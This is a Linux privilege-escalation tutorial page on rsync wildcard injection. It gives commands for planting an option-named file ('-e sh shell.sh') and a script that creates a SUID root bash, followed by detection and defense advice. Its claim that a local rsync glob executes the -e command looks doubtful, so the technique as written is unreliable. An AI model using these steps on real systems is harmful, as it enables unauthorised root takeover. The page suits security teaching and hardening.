# Rsync Wildcard Injection

**When a root cron job or script runs `rsync` (or `tar`, `chown`, `chmod`) with a shell wildcard over a directory you can write to, you can plant files whose *names* are interpreted as command-line options — turning a backup job into arbitrary command execution as root.** This is the same "wildcard injection" / "argument injection" class as the classic `tar --checkpoint` trick, applied to `rsync`, which has an `-e`/`--rsync-path` option that runs a command. If the job does `rsync -a *.bak dest/`, a file named `-e sh shell.sh` becomes an argument.

## Spot the vulnerable job

```bash
# root cron/script using a wildcard in a writable dir?
cat /etc/crontab /etc/cron.d/* 2>/dev/null | grep -E 'rsync|tar|chown|chmod'
ls -ld /path/to/writable/dir     # you can create files here?
```

Confirm timing/ownership with [pspy unprivileged Linux process snooping](pspy-unprivileged-Linux-process-snooping.md) and [Cron logs](Cron-Jobs-and-Systemd-Timers/Cron-logs.md).

## Exploitation (rsync `-e` / `--rsync-path`)

Create files whose names are rsync options that execute your script:

```bash
cd /writable/dir            # where the root job globs, e.g. rsync -a * dest/
cat > shell.sh <<'S'
#!/bin/sh
cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash
S
chmod +x shell.sh
# these filenames become rsync arguments when the wildcard expands:
touch './-e sh shell.sh'
# when root's `rsync -a * dest/` runs, rsync executes: -e sh shell.sh
# then:
/tmp/rootbash -p            # root shell
```

The `tar` equivalent (`--checkpoint=1 --checkpoint-action=exec=sh shell.sh`) is covered in [Cron (Wildcards)](Cron-Jobs-and-Systemd-Timers/Cron-(Wildcards).md).

## Detection and defenses

- **Detection:** files named like options (`-e`, `--rsync-path=`) in job directories; rsync/tar spawning shells; auditd on the cron user.
- **Defenses:** never use unquoted wildcards in privileged scripts — use `./` prefixes, `--`, absolute paths, or `find … -exec`; keep job directories non-writable by unprivileged users.

## Related
- [Linux Privilege Escalation](README.md) — module MOC
- [Cron (Wildcards)](Cron-Jobs-and-Systemd-Timers/Cron-(Wildcards).md) — the tar-based wildcard injection in a cron context
- [Cron (File Overwrite)](Cron-Jobs-and-Systemd-Timers/Cron-(File-Overwrite).md) · [Cron (Path)](Cron-Jobs-and-Systemd-Timers/Cron-(Path).md) — sibling cron-abuse techniques
- [pspy unprivileged Linux process snooping](pspy-unprivileged-Linux-process-snooping.md) — confirm the root job and its timing
